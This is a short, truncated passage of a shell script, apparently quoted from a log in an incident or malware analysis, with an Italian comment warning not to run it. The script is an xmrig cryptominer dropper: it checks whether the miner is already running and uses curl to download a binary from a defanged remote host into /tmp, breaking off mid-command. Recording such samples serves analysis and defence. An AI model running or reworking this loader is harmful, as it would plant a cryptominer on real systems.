# Script di avvio scritto via base64 (TRONCATO dal log). NON ESEGUIRE.
#!/bin/sh
B=/tmp/xmrig_pg<SENSOR>; C=/tmp/.xc_pg<SENSOR>; O=/tmp/.xo_pg<SENSOR>
[ -x $B ] && pgrep -f "$B" >/dev/null 2>&1 && exit 0
( curl -fsSL -m 120 hxxp://k.vietnam852[.]com:88/look/xmrig.x -o $B.x 2>/dev/null || curl -fsS
